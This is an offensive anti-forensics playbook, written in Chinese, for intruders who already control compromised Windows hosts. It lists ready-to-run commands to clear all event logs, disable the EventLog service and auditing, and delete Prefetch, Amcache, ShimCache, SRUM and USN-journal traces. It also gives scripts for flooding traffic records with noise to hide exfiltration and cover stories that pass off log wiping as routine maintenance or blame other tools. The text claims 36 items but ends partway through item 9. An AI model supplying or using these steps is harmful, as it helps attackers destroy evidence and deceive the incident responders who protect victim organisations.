# ANTI-FORENSICS-MANUAL — 反取证与清场作战卡

本卡定位：面向已取得主机 / 域 / 云控制权的操作员，解决"行动收尾阶段如何压缩取证面"的工程问题，全卡只谈可执行动作与可验证后果。
本卡定位：按 Windows 日志 → Windows 执行痕迹 → Linux 痕迹 → 网络侧 → 企业级取证对抗 五层给出命令、影响范围、副作用、恢复难度，每一条都标 `可恢复性`（不可恢复 / 需专门工具 / 常规取证可恢复）。
本卡定位：验收标准只有一条——取证方拿什么工具、从哪一层把这条证据捞回来；捞回来的那一条就是下一步必须处理或必须合法化的对象。

```
卡 ID      : ANTI-FORENSICS-MANUAL
域         : post-exp-ops / anti-forensics
覆盖手法   : 36（Windows 14 / Linux 7 / 网络 4 / 企业级 5 / 清单 2 / 不可清除 1 / 伪造误导 3）
依赖工具   : wevtutil · PsExec(-s) · fsutil · reg · SetMFT/setMACE · timestomp · cipher · sdelete
             auditctl · utmpdump · debugfs · journalctl · gcc · curl-impersonate/curl_cffi
             MFTECmd · EvtxECmd · NTFS Log Tracker · srum-dump · Volatility3 · ext4magic
恢复难度图例: 【不可恢复】取证方在本机层面拿不到，只能靠外部副本
             【需专门工具】原始文件已删/已改，必须上底层解析（$LogFile / journal / hive slack / unallocated）
             【常规取证可恢复】一条默认命令就能捞出来（Get-WinEvent / last / journalctl / Autopsy）
```

---

## 目录

| 段 | 内容 | 条目 |
|---|---|---|
| 一 | Windows 日志 | 1–5 |
| 二 | Windows 执行痕迹 | 6–14 |
| 三 | Linux 痕迹 | 15–21 |
| 四 | 网络侧痕迹 | 22–25 |
| 五 | 企业级取证对抗 | 26–30 |
| 六 | 清场检查清单 | 31–32 |
| 七 | 不可清除项清单 | 33 |
| 八 | 伪造与误导 | 34–36 |

---

# 一、Windows 日志

## 1. 事件日志整卷清除

### 1.1 wevtutil（原生，最稳）

```bat
:: 先枚举有哪些日志、各有多少条（不枚举就盲清，等于自己制造 1102 空窗）
wevtutil el
wevtutil gl Security
wevtutil gli Security

:: 逐卷清除（顺序无所谓，但每清一卷产生一条 1102/104）
wevtutil cl System
wevtutil cl Security
wevtutil cl Application
wevtutil cl Setup
wevtutil cl "Microsoft-Windows-PowerShell/Operational"
wevtutil cl "Microsoft-Windows-Windows Defender/Operational"
wevtutil cl "Microsoft-Windows-TaskScheduler/Operational"
wevtutil cl "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational"
wevtutil cl "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational"
wevtutil cl "Microsoft-Windows-Sysmon/Operational"
wevtutil cl "Microsoft-Windows-Bits-Client/Operational"
wevtutil cl "Microsoft-Windows-WMI-Activity/Operational"
wevtutil cl "Microsoft-Windows-AppLocker/EXE and DLL"
wevtutil cl "Microsoft-Windows-CodeIntegrity/Operational"
```

一次性清掉所有 `RecordCount > 0` 的日志（会把 1102 一次打满，慎用）：

```powershell
Get-WinEvent -ListLog * -ErrorAction SilentlyContinue |
  Where-Object { $_.RecordCount -gt 0 } |
  ForEach-Object { wevtutil cl "$($_.LogName)" }
```

### 1.2 Clear-EventLog / .NET（无 wevtutil 二进制时的替代）

```powershell
Clear-EventLog -LogName System, Application, Security
Get-EventLog -LogName Security -Newest 1 | Clear-EventLog
# 纯 .NET，不落地任何 exe，命令行里不出现 wevtutil 字样
$s = [System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession
$s.ClearLog("Security"); $s.ClearLog("System"); $s.ClearLog("Application")
```

**影响范围**
- `Security`：清掉本机全部审核记录（4624/4625/4672/4688/4698/4768/4769/4776/5140 全部消失）；需管理员 + `SeSecurityPrivilege`（即 Administrators 已具备）。
- `System`：服务安装（7045）、驱动加载、蓝屏、时间服务、EventLog 服务自身生命周期全部消失。
- `Application`：应用崩溃、MSSQL/IIS/ESM 日志消失。
- `Microsoft-Windows-*/Operational`：PowerShell 4104、Defender 1116/1117、任务计划 106/200/201、远程桌面登录 21/25 消失。
- **不影响**：WEF（Windows Event Forwarding）已经转发出去的副本、EDR/SIEM 云端副本、`C:\Windows\System32\winevt\Logs\*.evtx` 在卷影副本中的旧版本。

**副作用**
- 每清一卷生成一条元事件：Security → **1102**（"The audit log was cleared"，含 `SubjectUserName` / `SubjectDomainName` / `SubjectLogonId`）；System / Application → **104**。
- `1102` 里的 `SubjectLogonId` 指向清除者的登录会话。如果顺手把该会话的 4624 也清了，`1102` 就指向一个"不存在的登录"——这本身是比不清更硬的证据。
- `.evtx` 被清后文件长度归零重建，`EventRecordID` 从 1 重新计数 → SIEM 侧看到的是"记录号回绕"，这是标准 SOC 高危规则（可能比 1102 更早触发）。
- 若日志处于 WEF 订阅推送状态，目标卷清空会中断订阅并让 collector 端产生 gap 告警。
- 清除动作本身会写 `$UsnJrnl` / `$LogFile` / `$MFT`（`.evtx` 文件的 $SI 时间刷新）——`$MFT` 层的"多个 .evtx 同一秒被修改"是教科书级 IOC。

**可恢复性：需专门工具（本地）/ 不可恢复（外部副本）**
- 本地 `.evtx` 被 truncate 后，旧 4KB 页仍在未分配簇 → `bulk_extractor`（EVTX 记录签名 `ElfFile\0`）、`EvtxECmd`、X-Ways 的 carve、`Get-EvtxCarver` 可从 unallocated 捞回片段；成功率取决于清除后写入量。
- 卷影副本 / `wbadmin` 备份 / OneDrive-KFM 里的 `.evtx` 版本 → 常规取证可恢复。
- WEF collector、SIEM、EDR 云端 → 本机完全无法触及。

---

## 2. 选择性删除单条记录（"只删 4624 里那一条"）

### 2.1 先定位，`wevtutil qe` 只能查不能删

```bat
:: 按 EventID 拉取
wevtutil qe Security /q:"*[System[(EventID=4624)]]" /f:text /c:20 /rd:true
:: 按用户过滤（XPath 里查 EventData 必须写全 Data[@Name=...]）
wevtutil qe Security /q:"*[System[(EventID=4624)]] and *[EventData[Data[@Name='TargetUserName']='administrator']]" /f:xml /c:100 /rd:true > C:\Windows\Temp\4624.xml
:: 按时间窗过滤（/q 里用 TimeCreated，注意 UTC）
wevtutil qe Security /q:"*[System[TimeCreated[@SystemTime>='2026-11-16T00:00:00.000Z' and @SystemTime<='2026-11-16T23:59:59.000Z']]]" /f:text /c:5000 > C:\Windows\Temp\window.txt
```

`wevtutil qe` 的 `/q` 是 **XPath 1.0 子集**（只支持 `System`、`EventData`、`UserData` 三棵树 + 布尔运算），不支持 `contains()` 之外的多数函数，也不支持 `starts-with` 到 EventData 的嵌套属性。

### 2.2 真实操作限制（这条路必须在开工前就知道）

Windows 没有"删除单条事件记录"的公开 API。EventLog 服务把 `.evtx` 当 chunked 文件管理，任何写操作都是 chunk 级追加/覆盖，不存在"移除一条记录"的事务语义。可行路径只有三种，全部有硬伤：

| 路径 | 命令 / 工具 | 硬伤 |
|---|---|---|
| 改大小让老记录自然淘汰 | `wevtutil sl Security /ms:1048576`（把上限压到 1MB） | 不产生 1102，但 `wevtutil gl` / GPO 对账立刻发现上限被改；只会淘汰最老的，删不掉"最近那一条" |
| 导出→过滤→重建 .evtx 覆盖 | `wevtutil epl Security C:\b\sec.evtx` → 离线编辑 → 停服务替换文件 | 覆盖后 `EventRecordID` 与 channel 元数据（`ChannelAccess` 的 `Access`/`NextRecordId` 在注册表 `HKLM\SYSTEM\CurrentControlSet\Services\EventLog\Security`）不匹配 → 事件查看器报 15000/15003，日志直接打不开，比留着更醒目 |
| 用 python-evtx / Evtx 库写新 chunk | `pip install python-evtx`；`Evtx` 库可 append，重写 chunk | 会破坏 chunk 的 CRC 与 `EventRecordID` 单调性；Windows 自身会拒绝加载损坏 chunk 并丢整段 |

停服务是前置条件，而 EventLog 有依赖服务，详见第 3 条：

```bat
:: 想离线编辑必须先把服务按住
sc query EventLog
psexec -s -i cmd.exe            :: SYSTEM 身份，TrustedInstaller 级操作需要
```

**结论（这一条的价值就在于它不可行）**：Windows 上"精确删一条"的最优解不是删，而是 **2.3 的三条替代路线**。

### 2.3 替代路线（实际作战用这三条）

1. **挤**：把日志上限压小 + 用合法高频事件把目标记录挤出窗口（详见第 34 条时间点轰炸）。
2. **断**：让日志产生中断（服务停/磁盘满），使取证方看到的是"缺失段"而不是"被删的某条"，缺失段的归因难度高于单条矛盾。
3. **合法化**：不删，靠变更单/合规归档脚本解释（见第 4 条）。

```bat
:: 断：把 Security 上限压到 1MB，让记录滚动淘汰而不触发 1102
wevtutil sl Security /ms:1048576
:: 恢复默认（128MB）
wevtutil sl Security /ms:134217728
:: 查询当前配置留证/自查
wevtutil gl Security | findstr /i "maxSize"
```

**影响范围**：仅目标 channel；不改动其他日志。
**副作用**：`/ms` 改小后老记录被物理覆盖（不可 carve），但注册表配置项变化 + GPO 基线比对是硬 IOC；若域内由 GPO 统一下发日志大小，改完下一次 `gpupdate` 会被刷回并在 DC 侧留下 `gpupdate` 记录。
**可恢复性：不可恢复（被覆盖的记录）/ 需专门工具（保留 `EventRecordID` 缺口，缺口本身可被 `EvtxECmd` 统计出来）**

---

## 3. 停用 EventLog 服务（`sc stop EventLog`）

```bat
:: 试探性停止（多数环境直接被依赖拒绝）
sc stop EventLog
net stop eventlog /y

:: 看依赖关系（谁在拖住它）
sc enumdepend EventLog
sc qc EventLog

:: 改启动类型（重启后不自动起）
sc config EventLog start= disabled
reg add "HKLM\SYSTEM\CurrentControlSet\Services\EventLog" /v Start /t REG_DWORD /d 4 /f

:: 硬杀承载进程（最暴力：eventlog 在独立 svchost 里）
tasklist /svc | findstr /i eventlog
taskkill /f /pid <PID>
```

### 3.1 会发生什么（务必按实际反应预判）

- `sc stop EventLog` 通常返回 **1052 / 1051**："该服务无法停止，因为它有依赖服务"或"服务没有响应控制功能"——EventLog 被 RPC、Task Scheduler、WinRM、Diagnostic Policy 等一大票服务依赖。
- 若成功停止（部分精简系统），**内核与客户端 DLL 里已有的事件缓冲不会立刻落盘**：`Advapi32`/`wevtapi` 在每个进程内缓冲事件，服务不在时事件留在内存；服务重启后**已缓存的会补写**，超出缓冲的**直接丢**。这就是"停了也没干净"的根源。
- 停止动作本身在 System 写 **6006**（"Event log service was stopped"），下次启动写 **6005** + **6009/6010**（版本信息），改 disabled 后重启会得到 **7000 / 7001 / 7009 / 7031 / 7034** 一串失败记录。整串"服务生命周期的异常"是 SOC 里比 1102 更早命中的规则。
- 强杀 svchost（承载 eventlog 的那个实例）→ 系统进入 `CRITICAL_PROCESS_DIED` 或直接重启，重启后 System 日志里一串 6008（非正常关机）+ 41（Kernel-Power）。
- 停服期间 Security 审核仍由 LSASS 生成，只是无法落盘 → 审核策略在 `auditpol /get /category:*` 里看起来没变，取证方靠"审核开启但事件为空"反推覆盖。

### 3.2 更隐蔽的等价物（不碰服务）

```bat
:: 关掉单个日志的启用状态（比停服务安静）
wevtutil sl "Microsoft-Windows-PowerShell/Operational" /e:false
wevtutil sl "Microsoft-Windows-Windows Defender/Operational" /e:false
wevtutil sl "Microsoft-Windows-TaskScheduler/Operational" /e:false
:: 关掉审核子类别（不产生 1102，但产生 4719 审核策略变更）
auditpol /set /subcategory:"Logon" /success:disable /failure:disable
auditpol /set /subcategory:"Process Creation" /success:disable /failure:disable
auditpol /get /category:* > C:\Windows\Temp\auditpol.txt
```

**影响范围**：`/e:false` 只关该 channel 的写入，不影响其他日志；`auditpol` 改的是审核策略（全局）。
**副作用**：`/e:false` 在 channel 元数据里留痕（`wevtutil gl` 的 `enabled: false`）；`auditpol /set` 产生 **4719**（审核策略变更）——想清 4719 又回到清日志的死循环。
**可恢复性：不可恢复（停服时段丢失的事件）/ 常规取证可恢复（6005/6006/7000/7034 与 4719 全部在 System 里）**

---

## 4. 清除动作自身的痕迹：1102 无法避免，只能解释

### 4.1 1102 / 104 的完整字段（解释前必须背下来）

| 事件 | 日志 | 关键字段 | 取证价值 |
|---|---|---|---|
| 1102 | Security | `SubjectUserName`、`SubjectDomainName`、`SubjectLogonId`、`Channel`、`BackupPath`（若有） | 直接点名清除者账号与登录会话 |
| 104 | System / Application | `param1`（日志名）、`param2`（清除者，通常是机器名或账号） | 清除时间与目标卷 |
| 4719 | Security | `CategoryId`、`SubcategoryGuid`、`AuditPolicyChanges` | 审核策略被改（`%%8448` = 成功审核已删除） |
| 6005/6006 | System | — | 日志服务停启窗口 |
| 1100 | Security | `UserData` | 审核子系统关闭（策略被卸载） |

### 4.2 四条可落地的解释路线（按可信度排序）

1. **合规归档**：把清除包装成"日志归档后清空"的标准运维动作。需要配套三件套：归档产物（`wevtutil epl` 出来的 `.evtx` 放在备份目录）、执行脚本（`C:\ProgramData\Ops\archive-logs.ps1`）、计划任务（`\Microsoft\Windows\Maintenance\LogArchive`，`schtasks /query /tn` 可查到）。三条同时存在时，1102 的叙述成立度大幅上升。
2. **容量事故**：把上限压小（第 2.3 条）让记录自然滚动，不产生 1102，只留 `wevtutil gl` 的配置差异 + 一条"磁盘空间告警"。这条路线不需要解释任何元事件。
3. **第三方工具背锅**：把清除归因到"安全加固脚本 / 漏洞扫描器 / 备份软件"的已知行为。需要该工具在环境里真实存在，且时间点能对上（否则等于凭空指认，反而暴露）。
4. **灰度到"非 Security"**：只清 System/Application（104，社会关注度低），Security 靠滚动淘汰。运维习惯上非 Security 日志被清远比 Security 被清常见。

### 4.3 必须接受的矛盾（解释不掉的）

- `SubjectLogonId` 指向的会话若已从 4624 消失 → 自证删除。
- `Channel` 字段点名了被清的日志 → 解释不了"为什么只清 PowerShell 和 Defender 两块"。
- 若同时改了审核策略（4719）+ 清日志（1102）+ 改日志上限（无事件但配置差异）→ 三条独立证据构成"主动反取证"的完整链条，任何叙述都压不住。

**影响范围**：无（这一条是叙事工程，不是命令）。
**副作用**：任何解释都会把"清除"变成可归因事件；解释得越完整，可追溯的配角（脚本、任务、账号）越多。
**可恢复性：不可恢复（1102/104 一旦生成，删它就是再生成一条）**

---

## 5. 关键事件 ID 对照表（清场前先知道自己在删什么）

| EventID | 日志 | 含义 | 取证方向 | 清场的正确处理 |
|---|---|---|---|---|
| **4624** | Security | 登录成功（`LogonType` 2 交互 / 3 网络 / 10 RDP / 5 服务 / 9 RunAs） | LogonType + `IpAddress` + `WorkstationName` + `LogonProcess` = 攻击路径 | 与 4634 成对；清掉会留下孤立 4634 |
| **4625** | Security | 登录失败（`Status` 0xc000006d 密码错 / 0xc0000064 用户不存在） | 爆破节奏、用户名枚举 | 大量 4625 是噪声，可留作"攻击来自外部"的伪装 |
| **4648** | Security | 显式凭据登录（`runas`、`net use /user:`、`psexec -u`） | `TargetUserName` + `TargetServerName` = 横向证据 | 横向必留，按第 34 条制造同类噪声淹没 |
| **4672** | Security | 分配特殊权限（管理员登录必出） | 与 4624 配对 = 提权发生 | 与 4624 强绑定，单删 4672 反而矛盾 |
| **4688** | Security | 进程创建（需开"审核进程创建"+"命令行包含在进程创建事件中"） | 完整命令行 = 最有价值的一条 | 若 GPO 未开命令行，只有 exe 名；Sysmon 1 是更全的副本 |
| **4698** | Security | 计划任务创建（`TaskContent` 里含完整 XML） | 任务名、执行路径、触发器 | `schtasks /delete` 只删任务，4698 仍在；需连 4699/4702 一起看 |
| **7045** | System | 服务安装（`ImagePath`、`ServiceType`、`AccountName`） | 服务持久化、驱动加载 | `sc delete` 后 7045 永久保留在 System；PsExec 必留 |
| **4768** | Security（DC） | Kerberos TGT 请求（`TicketOptions` 0x40810010 = 正常，0x40810000 = 弱加密） | AS-REQ 的 `EncryptionType` 0x17=RC4 → Kerberoast/AS-REP roast 信号 | 在 DC 上，本机无法清（见第 28 条） |
| **4769** | Security（DC） | Kerberos TGS 请求（`ServiceName`、`TicketEncryptionType` 0x17=RC4） | SPN 扫描、Kerberoast 的 RC4 票据 | 同上 |
| **4776** | Security（DC/本机） | NTLM 凭据校验（`PackageName`、`TargetUserName`、`Workstation`） | PTH、brute force 的 NTLM 侧 | 与 4624 Type 3 配对 |
| **5140** | Security | 访问网络共享（需开"审核文件共享"） | `ShareName` + `IpAddress` = 横向的文件证据 | 5145 是详细版（含访问的文件/对象名） |

配套必须记住的邻接 ID（清场时容易漏）：

| EventID | 日志 | 含义 |
|---|---|---|
| 4634 / 4647 | Security | 注销 / 用户发起注销（4624 的配对，孤立即异常） |
| 4673 / 4674 | Security | 调用特权服务 / 对特权对象操作 |
| 4104 | PowerShell/Operational | ScriptBlock 记录（内容级，最有杀伤力） |
| 4103 | PowerShell/Operational | Module logging |
| 4100 / 400 / 403 / 600 | PowerShell/Operational | 引擎状态、引擎启停（v2 引擎启动是硬 IOC） |
| 800 | PowerShell/Operational | Pipeline 执行详情 |
| 106 / 200 / 201 | TaskScheduler/Operational | 任务已注册 / 已执行 / 已完成 |
| 21 / 22 / 25 | TerminalServices-LocalSessionManager/Operational | RDP 登录成功 / Shell 启动 / 重连 |
| 1149 | TerminalServices-RemoteConnectionManager/Operational | RDP 网络层认证成功（含源 IP） |
| 1116 / 1117 | Windows Defender/Operational | 检测到恶意软件 / 已采取行动 |
| 5001 / 5007 | Windows Defender/Operational | 实时保护被关闭 / 配置被改 |
| 1 / 6 / 7 / 8 / 10 / 11 / 13 / 22 | Sysmon/Operational | 进程/驱动加载/镜像加载/远程线程/DNS/文件创建/注册表/DNS 查询 |
| 1102 / 104 / 4719 / 1100 | Security / System | 日志清除 / 审核策略变更 / 审核子系统关闭 |
| 41 / 6008 / 1001 | System | 非正常关机 / 意外关机 / WER 报告提交 |

**影响范围**：对照表本身是"决策依据"，用于判断哪些记录必须处理、哪些留着反而有利。
**副作用**：无。
**可恢复性：不适用（元知识条目）**

---

# 二、Windows 执行痕迹

## 6. Prefetch：`*.pf` 删除与禁用

```bat
:: 1) 看现状（用户态可读，删除需 SYSTEM/TrustedInstaller）
dir /a C:\Windows\Prefetch\*.pf | find /c ".pf"
dir /a C:\Windows\Prefetch\ReadyBoot\*.fx

:: 2) 以 SYSTEM 身份删除（Prefetch 目录默认只有 SYSTEM 有写权限）
psexec -s -i -d cmd.exe /c "del /f /q C:\Windows\Prefetch\*.pf"
psexec -s -i -d cmd.exe /c "del /f /q C:\Windows\Prefetch\ReadyBoot\*.fx"
psexec -s -i -d cmd.exe /c "del /f /q C:\Windows\Prefetch\Layout.ini"

:: 3) 关掉生成（三处都要，否则只关一半）
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v EnablePrefetcher /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v EnableSuperfetch /t REG_DWORD /d 0 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v EnableBootTrace /t REG_DWORD /d 0 /f
:: 1=仅应用 2=仅启动 3=全部（默认 3）；0=全关
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters"
```

PowerShell 等价（避开 cmd 命令行痕迹）：

```powershell
Remove-Item -Path C:\Windows\Prefetch\* -Include *.pf,*.fx -Force -ErrorAction SilentlyContinue
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters' -Name EnablePrefetcher -Value 0
```

**影响范围**
- `C:\Windows\Prefetch\*.pf`：每个执行过的 PE 一个文件，文件名 `<EXE名大写>-<8位路径哈希>.pf`，内含**前 10 秒加载的全部文件/设备引用**、执行次数、最后执行时间（8 字节 FILETIME）→ 取证方用它重建"某程序在某时刻运行过"。
- `ReadyBoot\*.fx`：启动轨迹，含引导期加载的驱动与 DLL 顺序。
- 注册表 `PrefetchParameters`：全局开关。
- **不影响**：`C:\Windows\System32\LogFiles\` 下的其他日志；Amcache/ShimCache 是另一套（第 7 条）。

**副作用**
- 禁用后系统启动与常用程序启动变慢（可测量：`winsat disk` 前后对比、`ReadyBoot` 触发的 boot 时间变化），性能回归会被运维注意到。
- 删除 `.pf` 后 `Layout.ini` 变空，磁盘碎片整理/启动优化重新学习，`C:\Windows\Prefetch` 目录本身 `$MFT` 的 $SI 时间刷新 + 目录项全部重写。
- 删除动作需要 SYSTEM，`psexec -s` 会**创建并删除一个临时服务**（`PSEXESVC`）→ System 日志 **7045** + `HKLM\SYSTEM\CurrentControlSet\Services\PSEXESVC` 残留 + `C:\Windows\PSEXESVC.exe` 可能残留。**这一步自己制造的证据比 .pf 更重**。
- 更轻的替代：用 `wmic /node:localhost process call create` 或已有的 SYSTEM 计划任务执行删除，避免 PsExec 的 7045。

**可恢复性：常规取证可恢复（部分）**
- `.pf` 文件被删后，`$MFT` 里残留的文件名就是 `<EXE名>-<哈希>.pf` → **被删除的程序名依然可读**（`MFTECmd --csv` 或 `fsutil usn readjournal` 里能看到 `FILE_DELETE` 记录带的文件名）。这是最容易翻车的一点：删了 `.pf` 也删不掉"程序名"。
- `.pf` 内容被覆盖后（无覆盖时 4KB 页可能完整残留）→ `WinPrefetchView` / `PECmd` 可从 unallocated 恢复部分内容（执行次数、最后执行时间在文件头，最容易被捞回）。
- 禁用（`EnablePrefetcher=0`）→ 之后不再生成，这一段**不可恢复**；但"禁用状态"本身在注册表里，且与"该机器历史上 Prefetch 正常生成"对比即暴露。

---

## 7. Amcache / ShimCache（AppCompatCache）

### 7.1 Amcache（`Amcache.hve`，独立注册表 hive 文件）

```bat
:: 看文件与事务日志（.LOG1/.LOG2 里存着未提交的旧数据，必须一起处理）
dir /a C:\Windows\AppCompat\Programs\Amcache.hve*
:: 挂载并查看
reg load HKLM\Amcache C:\Windows\AppCompat\Programs\Amcache.hve
reg query "HKLM\Amcache\Root\InventoryApplicationFile" /s | findstr /i "evil payload"
reg query "HKLM\Amcache\Root\InventoryApplication" /s
:: 只清关键子键（保留 hive 结构）
reg delete "HKLM\Amcache\Root\InventoryApplicationFile" /f
reg delete "HKLM\Amcache\Root\InventoryApplication" /f
reg delete "HKLM\Amcache\Root\File" /f
reg unload HKLM\Amcache

:: 或整文件删除（必须连 LOG 一起删，否则重载时回滚出旧数据）
del /f /q C:\Windows\AppCompat\Programs\Amcache.hve
del /f /q C:\Windows\AppCompat\Programs\Amcache.hve.LOG1
del /f /q C:\Windows\AppCompat\Programs\Amcache.hve.LOG2
```

Amcache 里最有价值的是 `Root\InventoryApplicationFile\<hash>` 键下的值：
`LowerCaseLongPath`（完整路径）、`FileId`（原始 VolumeID+FileID，可定位来源介质）、`LinkDate`（PE 编译时间）、`Size`、`Version`、`Publisher`、`BinFileVersion`、`ProductName`。**即使 exe 已删，这些仍然在**。

### 7.2 ShimCache（AppCompatCache，在 SYSTEM hive 里）

```bat
:: Win10/11 位置：值名 AppCompatCache（REG_BINARY），仅含路径+是否执行+最后修改时间
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache" /v AppCompatCache
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatibility" /v AppCompatCache

:: 在线删除（不可靠：内核在关机时会把内存里的副本写回）
reg delete "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache" /v AppCompatCache /f
```

关键机制：Win8 之后 **AppCompatCache 由内核维护在内存，只在正常关机/重启的 flush 阶段写回注册表**。所以：

- 在线 `reg delete` 后**立刻重启 → 旧数据被内存副本写回，白干**。
- 正确做法只有两条：
  1. `reg delete` 后**直接断电/硬重启**（不走 flush），内存副本丢失 → hive 里留下已删除的空值。副作用：产生 Kernel-Power 41 + 6008，比不清更可疑。
  2. **离线编辑**（WinPE 挂载 SYSTEM hive，或不挂载直接 `reg load` 到另一个键下改）：
  ```bat
  :: WinPE 或另一系统里
  reg load HKLM\OFFLINE C:\Windows\System32\config\SYSTEM
  reg delete "HKLM\OFFLINE\ControlSet001\Control\Session Manager\AppCompatCache" /v AppCompatCache /f
  reg unload HKLM\OFFLINE
  ```

**影响范围**
- Amcache：应用兼容性遥测、部分安装器行为；删除后 Windows 自动重建空 hive（`Programs\` 目录 $SI 时间刷新）。
- ShimCache：应用兼容性判断（"这个程序之前跑过吗"），影响 UAC 兼容性提示与部分 shim 引擎行为；删除后功能无感。
- **不影响**：SRUM（第 8 条）、Prefetch（第 6 条）、`Microsoft-Windows-Application-Experience` 事件日志（`Microsoft-Windows-Application-Experience/Program-Telemetry`，可能另有副本）。

**副作用**
- 删 `Amcache.hve` 会让部分安装器/兼容性评估首次运行变慢；`Programs` 目录下文件被重建 → 目录时间戳暴露"刚刚被动过"。
- `reg delete` 只删键不收缩 hive → 旧数据留在 hive 的 **slack（未分配页）** 里，`Registry Explorer`/`hivex` 可直接读出被删的键名与值。**这才是 Amcache 清理最容易翻车的地方**（见可恢复性）。
- 离线改 SYSTEM hive 会破坏 hive 的 `Sequence1/Sequence2` 校验 → 若只改一半断电，hive 报"文件损坏"，Windows 走 `RegBack`/重建，可能整段配置回退。

**可恢复性**
- Amcache 整文件删除 → **需专门工具**：从 unallocated carve `.hve`（签名 `regf`），或用 `hivex`/`yarp` 读 volume shadow 里的旧版本；`.LOG1/.LOG2` 未删则**常规取证可恢复**（事务日志会重放出被删键）。
- 只做 `reg delete` → **需专门工具**（hive slack + `hivex` 的 `hivexsh` 遍历未分配 cell，能列出被删键名）。
- ShimCache 离线清空 → **需专门工具**（pagefile/hiberfil 里的内存副本、volume shadow 的旧 SYSTEM hive）；在线删除后重启 → 常规取证可恢复（数据其实没删掉）。

---

## 8. SRUM（`SRUDB.dat`，系统资源使用监控）

```bat
:: 定位（ESE 数据库 + 事务日志）
dir /a C:\Windows\System32\sru\
:: 典型内容：SRUDB.dat  SRUDB.jfm  sru.log（存在时）

:: 必须先停依赖服务，否则文件被独占
sc stop DPS
sc stop WdiServiceHost
sc stop WdiSystemHost
sc query DPS

:: 备份后删除（备份用于核对"删干净了没"）
copy /y C:\Windows\System32\sru\SRUDB.dat C:\Windows\Temp\SRUDB.bak
del /f /q C:\Windows\System32\sru\SRUDB.dat
del /f /q C:\Windows\System32\sru\SRUDB.jfm
del /f /q C:\Windows\System32\sru\sru.log

:: 无 wmic 时用 PowerShell 停服务（Dep 链会自动带停）
Stop-Service DPS -Force
:: 重启后系统会自动重建空库（sru 目录 $SI 时间刷新 = 强 IOC）
sc start DPS
```

SRUM 里到底有什么（决定要不要动它）：

| 表 | 内容 | 取证价值 |
|---|---|---|
| `NetworkUsages` / `NetworkConnectivity` | 每进程每小时的上/下行字节数、接口 LUID、连接时长 | 证明外带存在与体量 |
| `AppResourceUsage` | 每进程 CPU/读写/网络 | 证明某程序真实运行时长 |
| `EnergyUsage` | 能耗（含进程） | 旁证 |
| `PushNotifications` / `AppTimelineProvider` | 通知与时间线 | 旁证 |

**影响范围**：只影响 DPS（Diagnostic Policy Service）与 WDI 两个宿主；SRUM 保留期 60 天（按小时聚合），删除即全丢。
**副作用**
- 停 DPS 会连带停掉诊断策略、部分故障排查、`Get-Counter` 的部分数据源、磁盘用量统计（`Settings > Storage` 失准）。
- 删除后系统重建空库；但 `sru` 目录与 `SRUDB.dat` 在 `$MFT` 里留下"删除+新建"两条记录，且 `$UsnJrnl` 有 `FILE_DELETE` + `FILE_CREATE`，**时间点精确到秒**。
- SRUDB 的 ESE 页在删除后短时间内在 unallocated 里相当完整（ESE 是固定 4KB/8KB 页，carve 成功率极高）。

**替代方案（不删库，只污染）**
- **时间点轰炸**：在目标时间窗前制造大量合法高流量进程（`curl` 大文件、`robocopy` 大目录、`Invoke-WebRequest` 下载 ISO），让 `NetworkUsages` 的 60 天/小时桶里塞满你自己的噪声，把真实外带流量埋进"背景流量"。
- **改系统时间让记录落错桶**：把时钟推到另一个小时/另一天再执行外带 → SRUM 的时间桶错位。但**这会产生与 SIEM 接收时间、DC 侧 Kerberos 时间（5 分钟偏差即拒票）的硬矛盾**，代价远大于收益。
- 用 **内核直连 / 不落 SRUM 的协议栈**（原始 socket 走 `WFP` 之外的路径基本做不到；走 DNS 隧道同样计入 NetworkUsages）。

```powershell
# 时间点轰炸模板：制造 30 分钟合法大流量噪声（放在真实动作之前）
$sw=[Diagnostics.Stopwatch]::StartNew()
1..20 | ForEach-Object {
  Invoke-WebRequest -Uri "https://speed.cloudflare.com/__down?bytes=52428800" -OutFile "$env:TEMP\n$_`.bin" -UseBasicParsing
}
$sw.Elapsed
Remove-Item "$env:TEMP\n*.bin" -Force
```

**可恢复性**
- `SRUDB.dat` 删除 → **需专门工具**（从 unallocated carve ESE 页，`srum-dump` 需要完整库；用 `ESEDatabaseView`/`esedbexport` 对 carve 出的片段可读部分表）。删除后写入量越大成功率越低。
- 事务日志 `SRUDB.jfm` / `sru.log` 未删 → **常规取证可恢复**（可重放出最近未提交的页）。
- 删除动作本身 → **常规取证可恢复**（`$MFT` `$UsnJrnl` 的 `FILE_DELETE`，含文件名与时间）。
- 轰炸后的真实流量 → 埋进噪声，**需专门工具 + 大量人工比对**（不是不可恢复，是成本极高）。

---

## 9. USN Journal（`$UsnJrnl:$J`）

```bat
:: 查当前状态（JournalID / 最大 USN / 大小 / 增量）
fsutil usn queryjournal C:
fsutil usn enumdata 1 0 1 C:            :: 枚举前几条记录

:: 删除并停用（/d = delete, /n = 不提示确认）
fsutil usn deletejournal /d /n C:

:: 想只截断不清 ID：先删再建（JournalID 必变）
fsutil usn createjournal m=0x2000000 a=0x1000000 C:
fsutil usn queryjournal C:

:: 只清空文件内容（保留 journal 存在性，稍隐蔽）
:: 需要用底层工具把 $Extend\$UsnJrnl:$J 的 Data 流截断，例如 fsutil file seteof 对 $J 不适用
:: 实操：deletejournal + createjournal 是唯一稳定路径
```

